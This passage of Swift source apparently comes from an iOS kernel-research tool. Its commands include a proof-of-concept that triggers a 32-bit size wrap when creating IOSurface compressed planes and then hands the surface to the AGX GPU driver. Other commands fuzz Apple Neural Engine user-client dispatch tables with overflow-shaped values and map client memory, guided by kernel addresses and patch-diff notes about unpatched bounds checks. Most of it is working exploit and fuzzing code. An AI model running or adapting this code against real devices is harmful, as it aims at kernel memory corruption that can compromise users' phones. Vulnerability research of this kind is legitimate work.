                + "<key>IOSurfacePlaneWidth</key><integer>64</integer>"
                + "<key>IOSurfacePlaneHeight</key><integer>64</integer>"
                + "<key>IOSurfacePlaneBytesPerElement</key><integer>4</integer>"
                + "<key>IOSurfacePlaneBytesPerRow</key><integer>512</integer>"
                + "<key>IOSurfacePlaneSize</key><integer>65536</integer>"
                + "<key>IOSurfacePlaneCompressionType</key><integer>4</integer>"
                + "<key>IOSurfacePlaneDataRegionBytesPerSlice</key><integer>\(dataPerSlice)</integer>"
                + "<key>IOSurfacePlaneHeaderRegionBytesPerSlice</key><integer>\(headerPerSlice)</integer>"
                + "<key>IOSurfacePlaneCompressedTileWidth</key><integer>32</integer>"
                + "<key>IOSurfacePlaneCompressedTileHeight</key><integer>32</integer>"
                + "<key>IOSurfacePlaneBytesPerCompressedTileHeader</key><integer>8</integer>"
                + "<key>IOSurfacePlaneBytesPerTileData</key><integer>4096</integer>"
                + "<key>IOSurfacePlaneWidthInCompressedTiles</key><integer>2</integer>"
                + "<key>IOSurfacePlaneHeightInCompressedTiles</key><integer>2</integer>"
                + "<key>IOSurfacePlaneBytesPerRowOfTileData</key><integer>8192</integer>"
                + "<key>IOSurfacePlaneCompressedTileHeaderRegionOffset</key><integer>65536</integer>"
                + "<key>IOSurfacePlaneCompressedTileDataRegionOffset</key><integer>0</integer>"
                + "<key>IOSurfacePlaneBytesPerRowOfCompressedTileHeaderGroups</key><integer>0</integer>"
                + "</dict></array></dict></plist>\n"
        }

        func plane(_ header: UInt32) -> [String: Any] {
            return [
                "IOSurfacePlaneWidth": 64,
                "IOSurfacePlaneHeight": 64,
                "IOSurfacePlaneBytesPerElement": 4,
                "IOSurfacePlaneBytesPerRow": 512,
                "IOSurfacePlaneSize": 0x10000,
                "IOSurfacePlaneCompressionType": 4,
                "IOSurfacePlaneDataRegionBytesPerSlice": 0x4000,
                "IOSurfacePlaneHeaderRegionBytesPerSlice": header,
                "IOSurfacePlaneCompressedTileWidth": 32,
                "IOSurfacePlaneCompressedTileHeight": 32,
                "IOSurfacePlaneBytesPerCompressedTileHeader": 8,
                "IOSurfacePlaneBytesPerTileData": 4096,
                "IOSurfacePlaneWidthInCompressedTiles": 2,
                "IOSurfacePlaneHeightInCompressedTiles": 2,
                "IOSurfacePlaneBytesPerRowOfTileData": 8192,
                "IOSurfacePlaneCompressedTileHeaderRegionOffset": 65536,
                "IOSurfacePlaneCompressedTileDataRegionOffset": 0,
                "IOSurfacePlaneBytesPerRowOfCompressedTileHeaderGroups": 0,
            ]
        }

        func surfaceProps(_ header: UInt32) -> [String: Any] {
            return [
                "IOSurfaceWidth": 64,
                "IOSurfaceHeight": 64,
                "IOSurfaceBytesPerElement": 4,
                "IOSurfacePixelFormat": 1111970369,
                "IOSurfaceAllocSize": 0x10000,
                "IOSurfaceSliceCount": 4,
                "IOSurfacePlaneInfo": [plane(header)],
            ]
        }

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "f1test: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "f1test: IOKit dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to: (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to: (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to: (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let callFn = unsafeBitCast(fCM, to: CMFn.self)

        guard let dict = ioMatch("IOSurfaceRoot") else { return "f1test: IOSurfaceMatching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "f1test: IOSurfaceRoot not found\n" }

        // One IOSurfaceRoot connection kept open for the whole test, exactly as
        // the PoC does: create_surface() runs twice on the same conn and the
        // conn stays open through the AGX call. Closing the connection tears the
        // surfaces down, so any later lookup of the returned ID would fail.
        var conn: UInt32 = 0
        guard ioOpen(svc, task, 0, &conn) == 0, conn != 0 else {
            return "f1test: IOSurfaceRoot open failed\n"
        }
        defer { _ = ioClose(conn) }

        // Raw sel0 on that shared connection; it must NOT be closed here.
        func rawCreate(_ x: String, tag: String, _ lines: inout [String]) -> UInt32 {
            let bytes = Array(x.utf8) + [0]
            var sc: UInt64 = 0
            var out = [UInt8](repeating: 0, count: 0xc68)
            var outSz = 0xc68
            var soCnt: UInt32 = 0
            let kr: Int32 = bytes.withUnsafeBytes { src -> Int32 in
                out.withUnsafeMutableBytes { dst -> Int32 in
                    callFn(conn, 0, &sc, 1, src.baseAddress!, bytes.count,
                           nil, &soCnt, dst.baseAddress!, &outSz)
                }
            }
            func rd32(_ off: Int) -> UInt32 {
                guard off >= 0, off + 4 <= out.count else { return 0 }
                return out.withUnsafeBytes { $0.loadUnaligned(fromByteOffset: off, as: UInt32.self) }
            }
            let id = rd32(0x18)
            lines.append(String(format: "  raw sel0 %@: kr=0x%08x outSz=0x%x id=%u",
                                tag, UInt32(bitPattern: kr), outSz, id))
            if kr == 0 {
                lines.append(String(format: "    sliceCount=0x%x headerPerSlice=0x%x dataPerSlice=0x%x planeSize=0x%x",
                                    rd32(0x74), rd32(0x88 + 0x84), rd32(0x88 + 0x80), rd32(0x90)))
            }
            return kr == 0 ? id : 0
        }

        // The PoC's control surface: plain 64x64 BGRA, no plane info.
        func xmlNormal() -> String {
            return "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
                + "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
                + "<plist version=\"1.0\"><dict>"
                + "<key>IOSurfaceWidth</key><integer>64</integer>"
                + "<key>IOSurfaceHeight</key><integer>64</integer>"
                + "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
                + "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
                + "</dict></plist>\n"
        }

        var lines = ["f1test — IOSurface compressed-plane 32-bit wrap (PoC F1OOB)", "",
                     "  wrap : header=0x40000000 data=0x4000 slices=4 alloc=0x10000 -> (h+d)*s = 0x100010000 -> 0x10000",
                     "  ctrlw: header=0x4000     data=0x4000 slices=4 alloc=0x10000 -> 0x20000 (must be rejected)",
                     "  normal: plain 64x64 BGRA, no plane info (AGX control)"]

        // Public API path. Keep the accepted wrap ref alive for the whole
        // function so its ID stays valid across the AGX call.
        var publicRef: CFTypeRef?
        var publicSid: UInt32 = 0
        if let surfKit = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY),
           let fCreate = dlsym(surfKit, "IOSurfaceCreate"),
           let fGetID = dlsym(surfKit, "IOSurfaceGetID"),
           let fGetAlloc = dlsym(surfKit, "IOSurfaceGetAllocSize") {
            typealias CreateFn = @convention(c) (CFDictionary) -> Unmanaged<CFTypeRef>?
            typealias GetIDFn = @convention(c) (CFTypeRef) -> UInt32
            typealias GetAllocFn = @convention(c) (CFTypeRef) -> Int
            let createFn = unsafeBitCast(fCreate, to: CreateFn.self)
            let getIDFn = unsafeBitCast(fGetID, to: GetIDFn.self)
            let getAllocFn = unsafeBitCast(fGetAlloc, to: GetAllocFn.self)
            for (tag, header) in [("wrap", UInt32(0x40000000)), ("ctrl", UInt32(0x4000))] {
                let props = surfaceProps(header) as CFDictionary
                if let ref = createFn(props)?.takeRetainedValue() {
                    let sid = getIDFn(ref)
                    lines.append(String(format: "  IOSurfaceCreate %@: OK id=%u allocSize=0x%x",
                                        tag, sid, getAllocFn(ref)))
                    if tag == "wrap" { publicSid = sid; publicRef = ref }
                } else {
                    lines.append("  IOSurfaceCreate \(tag): returned NULL")
                }
            }
            dlclose(surfKit)
        } else {
            lines.append("  IOSurfaceCreate: IOSurface dlsym missing")
        }
        _ = publicRef

        // Raw sel0 XML path (what the PoC actually uses). The shared `conn`
        // stays open, so every surface created here remains live.
        let normalSid = rawCreate(xmlNormal(), tag: "normal", &lines)
        let wrapSid = rawCreate(xml(headerPerSlice: 0x40000000), tag: "wrap", &lines)
        let ctrlwSid = rawCreate(xml(headerPerSlice: 0x4000), tag: "ctrlw", &lines)

        let sid = wrapSid != 0 ? wrapSid : publicSid
        lines.append("  verdict: wrap \(wrapSid != 0 || publicSid != 0 ? "ACCEPTED" : "rejected")"
                     + ", ctrlw rejected (\(ctrlwSid == 0 ? "yes" : "NO"))")

        // Stage 2: AGX accelerator resource over the accepted surface, plus a
        // plain-surface control. Both IDs are live (the conn above is open).
        if wantAGX {
            if let agxMatch = ioMatch("AGXAcceleratorG14P") {
                let agxSvc = ioGet(0, agxMatch as UnsafeMutableRawPointer?)
                var aconn: UInt32 = 0
                let okr = ioOpen(agxSvc, task, 1, &aconn)
                lines.append(String(format: "  AGX open(type=1) kr=0x%08x conn=0x%x",
                                    UInt32(bitPattern: okr), aconn))
                if okr == 0, aconn != 0 {
                    defer { _ = ioClose(aconn) }
                    func agxSel8(_ surfaceID: UInt32) -> (Int32, UInt64, UInt64) {
                        var inBuf = [UInt8](repeating: 0, count: 0x100)
                        func w32(_ v: UInt32, _ off: Int) {
                            inBuf[off] = UInt8(v & 0xff)
                            inBuf[off + 1] = UInt8((v >> 8) & 0xff)
                            inBuf[off + 2] = UInt8((v >> 16) & 0xff)
                            inBuf[off + 3] = UInt8((v >> 24) & 0xff)
                        }
                        w32(0x82, 0x00)      // resource type
                        w32(0, 0x34)
                        w32(surfaceID, 0x38) // IOSurface ID
                        w32(0, 0x3c)
                        var out = [UInt8](repeating: 0, count: 0x1000)
                        var outSz = 0x1000
                        let akr: Int32 = inBuf.withUnsafeBytes { src -> Int32 in
                            out.withUnsafeMutableBytes { dst -> Int32 in
                                callFn(aconn, 8, nil, 0, src.baseAddress!, 0x100,
                                       nil, nil, dst.baseAddress!, &outSz)
                            }
                        }
                        func rd64(_ off: Int) -> UInt64 {
                            guard off + 8 <= out.count else { return 0 }
                            return out.withUnsafeBytes { $0.loadUnaligned(fromByteOffset: off, as: UInt64.self) }
                        }
                        return (akr, rd64(0x00), rd64(0x28))
                    }
                    for (label, id) in [("normal", normalSid), ("wrap", sid)] where id != 0 {
                        let (akr, ga, sp) = agxSel8(id)
                        lines.append(String(format: "  AGX sel8(type=0x82,%@ sid=%u): kr=0x%08x gpuVA=0x%llx span=0x%llx",
                                            label, id, UInt32(bitPattern: akr), ga, sp))
                    }
                }
            } else {
                lines.append("  AGX: IOServiceMatching failed")
            }
        }

        return lines.joined(separator: "\n") + "\n"
    }

    /// Exact IOConnectCallMethod shapes for AppleH11ANEInterface table @ 0x7dcf878 [O KC].
    private func cmdANEFuzz(args: [String]) -> String {
        let name = args.first ?? "H1xANELoadBalancer"
        let probes: [(Int, Int, Int, Int, Int)] = [
            (0, 0, 0x88, 0, 0x88), (1, 0, 0, 0, 0), (2, 0, 0x20, 0, 0),
            (3, 0, 0x20, 0, 0), (4, 0, 0x38, 0, 0x38), (5, 0, 0x38, 0, 0),
            (6, 0, 0x10, 0, 0), (7, 0, 0, 0, 0x80), (8, 0, 0x20, 0, 0),
            (9, 0, 0x20, 0, 0), (10, 0, 0x10, 0, 0x18),
        ]
        return ioExactMethodProbe(service: name, label: "anefuzz", probes: probes)
    }

    /// Structure-aware ANE sweep — targeted harness for the 27.2 ANE validation
    /// gaps (results/kernwrite_rerank_2026-11-05.md). B119 added, in
    /// `processInputBufferMappingInfo` (`0xfffffff0089cef88`), a
    /// `count < [obj+0x48]` bound before indexing ANE arrays, and in
    /// `0xfffffff00899ad70` integer-overflow checks on `(capacity+size)` /
    /// `(base+offset)` before `stp x8,x9,[x20,#0x70]`. A446 lacks both.
    /// For every selector with a struct input, sweep each 4-byte field with
    /// count/size-shaped values and report any kern_return differing from the
    /// zeroed baseline.
    /// Drive the generic client-memory map path — `IOConnectMapMemory64`
    /// (→ userclient `clientMemoryForType`, IOUserClient vtable slot 178).
    /// This is the one user-reachable IOUserClient entry point no on-device
    /// sweep has ever exercised: `anemap`/`ioscall`/`selsweep`/`imffuzz` all
    /// issue `IOConnectCall*Method`, never a memory map. For every `memoryType`
    /// it maps, reads the first word of the returned mapping (proof the range is
    /// really user-reachable) and unmaps it again.
    ///
    ///   iomap [SVC] [OPENTYPE] [MAXTYPE] [OPTS]
    private func cmdIOMap(args: [String]) -> String {
        let service = args.count > 0 ? args[0] : "IOSurfaceRoot"
        let openType = UInt32(args.count > 1 ? args[1] : "0") ?? 0
        let maxType = args.count > 2 ? (Int(args[2]) ?? 15) : 15
        let opts = args.count > 3 ? (UInt32(args[3], radix: 16) ?? 0) : 0
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "iomap: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fMap = dlsym(kit, "IOConnectMapMemory64"),
              let fUnmap = dlsym(kit, "IOConnectUnmapMemory64") else {
            return "iomap: dlsym missing (IOConnectMapMemory64)\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias MapFn = @convention(c) (UInt32, UInt32, UInt32,
                                          UnsafeMutablePointer<mach_vm_address_t>?,
                                          UnsafeMutablePointer<mach_vm_size_t>?,
                                          UInt32) -> Int32
        typealias UnmapFn = @convention(c) (UInt32, UInt32, UInt32,
                                            mach_vm_address_t, mach_vm_size_t) -> Int32
        let map = unsafeBitCast(fMap, to: MapFn.self)
        let unmap = unsafeBitCast(fUnmap, to: UnmapFn.self)
        guard let dict = ioMatch(service) else { return "iomap: IOServiceMatching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "iomap: \(service) not present\n" }
        var conn: UInt32 = 0
        let okr = ioOpen(svc, task, openType, &conn)
        if okr != 0 || conn == 0 {
            return String(format: "iomap: open %@ type %u failed 0x%08x\n",
                          service, openType, UInt32(bitPattern: okr))
        }
        defer { _ = ioClose(conn) }
        var lines = [String(format: "iomap: %@ openType=%u uid=%d opts=%#x",
                            service, openType, getuid(), opts)]
        for mt in 0...maxType {
            var addr: mach_vm_address_t = 0
            var size: mach_vm_size_t = 0
            let kr = map(conn, UInt32(mt), task, &addr, &size, opts)
            if kr == 0 && addr != 0 {
                var head = "unreadable"
                if let p = UnsafeRawPointer(bitPattern: UInt(addr)) {
                    head = String(format: "%#llx", p.load(as: UInt64.self))
                }
                lines.append(String(format: "  type %-2d MAP   kr=0x%08x addr=%#llx size=%#llx head=%s",
                                    mt, UInt32(bitPattern: kr), addr, size, head))
                _ = unmap(conn, UInt32(mt), task, addr, size)
            } else {
                lines.append(String(format: "  type %-2d ---   kr=0x%08x",
                                    mt, UInt32(bitPattern: kr)))
            }
        }
        return lines.joined(separator: "\n") + "\n"
    }

    private func cmdANEMap(args: [String]) -> String {
        // anemap [service] [type]
        // With a numeric 2nd arg the open type is forced (H1xANELoadBalancer
        // opens on 1 and 4); otherwise types 0..3 are tried. The probe list
        // covers table A (sels 0..10) and table B both as contiguous entries
        // (16..26) and as a standalone table (2..10 with B's shapes).
        let service = args.first ?? "H1xANELoadBalancer"
        let forcedType: UInt32? = args.count > 1 ? UInt32(args[1]) : nil
        let probes: [(Int, Int, Int, Int, Int)] = [
            (0, 0, 0x88, 0, 0x88), (1, 0, 0, 0, 0), (2, 0, 0x20, 0, 0),
            (3, 0, 0x20, 0, 0), (4, 0, 0x38, 0, 0x38), (5, 0, 0x38, 0, 0),
            (6, 0, 0x10, 0, 0), (7, 0, 0, 0, 0x80), (8, 0, 0x20, 0, 0),
            (9, 0, 0x20, 0, 0), (10, 0, 0x10, 0, 0x18),
            // table B contiguous (entries 16..26)
            (16, 0, 0x88, 0, 0x88), (17, 0, 0, 0, 0), (18, 1, 0xc50, 0, 0x40),
            (19, 0, 0x28, 0, 0), (20, 0, 0xc20, 0, 0), (21, 1, 0x828, 1, 0),
            (22, 0, 0x828, 0, 0), (23, 0, 0x10, 0, 0x18), (24, 0, 0x20, 0, 0),
            (25, 0, 0x208, 1, 0), (26, 1, 0, 0, 0),
            // table B standalone (sels 2..10 with B's shapes)
            (2, 1, 0xc50, 0, 0x40), (3, 0, 0x28, 0, 0), (4, 0, 0xc20, 0, 0),
            (5, 1, 0x828, 1, 0), (6, 0, 0x828, 0, 0),
            (9, 0, 0x208, 1, 0),
        ]
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "anemap: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "anemap: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        guard let dict = ioMatch(service) else { return "anemap: IOServiceMatching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "anemap: \(service) not present\n" }
        var conn: UInt32 = 0
        var usedType: UInt32 = 0
        var opened = false
        if let ft = forcedType {
            if ioOpen(svc, task, ft, &conn) == 0 && conn != 0 { usedType = ft; opened = true }
        } else {
            for t: UInt32 in 0...3 {
                conn = 0
                if ioOpen(svc, task, t, &conn) == 0 && conn != 0 { usedType = t; opened = true; break }
            }
        }
        if !opened { return "anemap: cannot open \(service) (type \(forcedType.map { String($0) } ?? "0..3"))\n" }

        let values: [UInt32] = [0x40, 0x100, 0x1000, 0x4000_0000, 0x7fff_ffff, 0xffff_fffe]

        func run(sel: Int, si: Int, st: Int, soc: Int, sos: Int,
                 fill: (inout [UInt8]) -> Void) -> Int32 {
            var input = [UInt64](repeating: 0, count: max(si, 1))
            var sIn = [UInt8](repeating: 0, count: max(st, 1))
            var sOut = [UInt8](repeating: 0, count: max(sos, 1))
            var out = [UInt64](repeating: 0, count: max(soc, 1))
            fill(&sIn)
            var soCnt: UInt32 = UInt32(soc)
            var stoCnt = sos
            let kr = sIn.withUnsafeBytes { src -> Int32 in
                sOut.withUnsafeMutableBytes { dst -> Int32 in
                    call(conn, UInt32(sel), input, UInt32(si),
                         st > 0 ? src.baseAddress! : nil, st, &out, &soCnt,
                         sos > 0 ? dst.baseAddress! : nil, &stoCnt)
                }
            }
            _ = out
            return kr
        }

        var lines = ["anemap: \(service) type \(usedType) uid=\(getuid()) — struct field sweep"]
        for (sel, si, st, soc, sos) in probes where st >= 4 {
            let base = run(sel: sel, si: si, st: st, soc: soc, sos: sos) { _ in }
            var hits: [String] = []
            var off = 0
            while off + 4 <= min(st, 0x100) {
                for v in values {
                    let kr = run(sel: sel, si: si, st: st, soc: soc, sos: sos) { s in
                        s[off] = UInt8(v & 0xff)
                        s[off + 1] = UInt8((v >> 8) & 0xff)
                        s[off + 2] = UInt8((v >> 16) & 0xff)
                        s[off + 3] = UInt8((v >> 24) & 0xff)
                    }
                    if kr != base {
                        hits.append(String(format: "    +%#04x=0x%08x -> 0x%08x",
                                           off, v, UInt32(bitPattern: kr)))
                    }
                }
                off += 4
            }
            lines.append(String(format: "  sel %-2d st_in=%#x base=0x%08x  distinct=%d",
                                sel, st, UInt32(bitPattern: base), hits.count))
            lines.append(contentsOf: hits.prefix(40))
        }
        _ = ioClose(conn)
        return lines.joined(separator: "\n") + "\n"
    }

    /// Open `service` with an explicit userclient TYPE and probe both ANE
    /// dispatch tables with their exact declared shapes.
    ///
    /// KC 24A446 has TWO back-to-back IOExternalMethodDispatch tables at
    /// 0xfffffff007dcf878 (stride 0x28): table A = entries 0..15
    /// (`0x…878`..`0x…a7f`), table B = entries 16..26 (`0x…af8`..). Table A
    /// sel 2 = 0xfffffff008a039e4; table B sel 2 = 0xfffffff008a04638, whose
    /// 7-level call chain reaches `processInputBufferMappingInfo`
    /// (0xfffffff0089cef88) — the function B119 hardens with a
    /// `count < [obj+0x48]` bound. H1xANELoadBalancer opens on type 1 AND type
    /// 4; if type 4 selects table B we have an app-reachable path to the gap.
    /// `anetype [service] [type]` — defaults H1xANELoadBalancer / 4.
    private func cmdANEType(args: [String]) -> String {
        let service = args.first ?? "H1xANELoadBalancer"
        let want = UInt32(args.count > 1 ? args[1] : "4") ?? 4
        let tableA: [(Int, Int, Int, Int, Int)] = [
            (0, 0, 0x88, 0, 0x88), (1, 0, 0, 0, 0), (2, 0, 0x20, 0, 0),
            (3, 0, 0x20, 0, 0), (4, 0, 0x38, 0, 0x38), (5, 0, 0x38, 0, 0),
            (6, 0, 0x10, 0, 0), (7, 0, 0, 0, 0x80), (8, 0, 0x20, 0, 0),
            (9, 0, 0x20, 0, 0), (10, 0, 0x10, 0, 0x18),
        ]
        let tableB: [(Int, Int, Int, Int, Int)] = [
            (0, 0, 0x88, 0, 0x88), (1, 0, 0, 0, 0), (2, 1, 0xc50, 0, 0x40),
            (3, 0, 0x28, 0, 0), (4, 0, 0xc20, 0, 0), (5, 1, 0x828, 1, 0),
            (6, 0, 0x828, 0, 0), (7, 0, 0x10, 0, 0x18), (8, 0, 0x20, 0, 0),
            (9, 0, 0x208, 1, 0), (10, 1, 0, 0, 0),
        ]
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "anetype: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fGetClass = dlsym(kit, "IOObjectGetClass"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "anetype: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let ioGetClass = unsafeBitCast(fGetClass, to:
            (@convention(c) (UInt32, UnsafeMutablePointer<CChar>?) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        guard let dict = ioMatch(service) else { return "anetype: IOServiceMatching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "anetype: \(service) not present\n" }
        var conn: UInt32 = 0
        let okr = ioOpen(svc, task, want, &conn)
        if okr != 0 || conn == 0 {
            return String(format: "anetype: open %@ type %d failed 0x%08x\n",
                          service, want, UInt32(bitPattern: okr))
        }
        var cname = [CChar](repeating: 0, count: 128)
        let ckr = cname.withUnsafeMutableBufferPointer { bp -> Int32 in
            ioGetClass(conn, bp.baseAddress)
        }
        let connClass = ckr == 0 ? String(cString: cname) : "?\(ckr)"

        func probe(_ sel: Int, _ si: Int, _ st: Int, _ soc: Int, _ sos: Int) -> UInt32 {
            var input = [UInt64](repeating: 0, count: max(si, 1))
            var sIn = [UInt8](repeating: 0, count: max(st, 1))
            var sOut = [UInt8](repeating: 0, count: max(sos, 1))
            var out = [UInt64](repeating: 0, count: max(soc, 1))
            var soCnt: UInt32 = UInt32(soc)
            var stoCnt = sos
            let kr = sIn.withUnsafeBytes { src -> Int32 in
                sOut.withUnsafeMutableBytes { dst -> Int32 in
                    call(conn, UInt32(sel), input, UInt32(si),
                         src.baseAddress!, st, &out, &soCnt,
                         dst.baseAddress!, &stoCnt)
                }
            }
            return UInt32(bitPattern: kr)
        }

        var lines = ["anetype: \(service) type \(want) client=\(connClass) uid=\(getuid())"]
        lines.append("  --- table A (entries 0..15) exact shapes ---")
        for (sel, si, st, soc, sos) in tableA {
            lines.append(String(format: "    A sel %-2d si=%d st=%#x so=%d sos=%#x -> 0x%08x",
                                sel, si, st, soc, sos, probe(sel, si, st, soc, sos)))
        }
        lines.append("  --- table B (entries 16..26) exact shapes ---")
        for (sel, si, st, soc, sos) in tableB {
            lines.append(String(format: "    B sel %-2d si=%d st=%#x so=%d sos=%#x -> 0x%08x",
                                sel, si, st, soc, sos, probe(sel, si, st, soc, sos)))
        }
        _ = ioClose(conn)
        return lines.joined(separator: "\n") + "\n"
    }

    /// Free-form ANE user-client call using the *client's* real dispatch
    /// shapes (table B). Unlike `anetype` (zeros only) and `anemap`
    /// (struct-only sweep) this can set scalarInput[0] and fill the
    /// structureInput, so it can steer the reachable path
    /// B5 → 0x8a00030 → 0x89ceac4 → 0x89cc598 → 0x89cef88 (the function
    /// 24B119 hardens with a `idx < [obj+0x48]` bound).
    ///
    ///   anecall [SVC] [SEL] [TYPE] [SCALAR0] [FILLHEX]
    ///   anecall sweep [SVC] [SEL] [TYPE] [SCALAR0] [VALHEX]
    private func cmdANECall(args: [String]) -> String {
        var rest = args
        var sweep = false
        if let i = rest.firstIndex(of: "sweep") { sweep = true; rest.remove(at: i) }
        let service = rest.count > 0 ? rest[0] : "H1xANELoadBalancer"
        let sel = rest.count > 1 ? (Int(rest[1]) ?? 5) : 5
        let want = UInt32(rest.count > 2 ? rest[2] : "4") ?? 4
        let scalar0 = rest.count > 3 ? (UInt64(rest[3], radix: 16) ?? 0) : 0
        let fillVal = rest.count > 4 ? (UInt32(rest[4], radix: 16) ?? 0) : 0

        // Table B declared shapes (selector → si, st, so, sos).
        let shapes: [Int: (Int, Int, Int, Int)] = [
            0: (0, 0x88, 0, 0x88), 1: (0, 0, 0, 0), 2: (1, 0xc50, 0, 0x40),
            3: (0, 0x28, 0, 0), 4: (0, 0xc20, 0, 0), 5: (1, 0x828, 1, 0),
            6: (0, 0x828, 0, 0), 7: (0, 0x10, 0, 0x18), 8: (0, 0x20, 0, 0),
            9: (0, 0x208, 1, 0), 10: (1, 0, 0, 0),
        ]
        let key = sel >= 16 ? sel - 16 : sel
        guard let sh = shapes[key] else { return "anecall: no known shape for sel \(sel)\n" }
        let (si, st, soc, sos) = sh

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "anecall: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "anecall: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
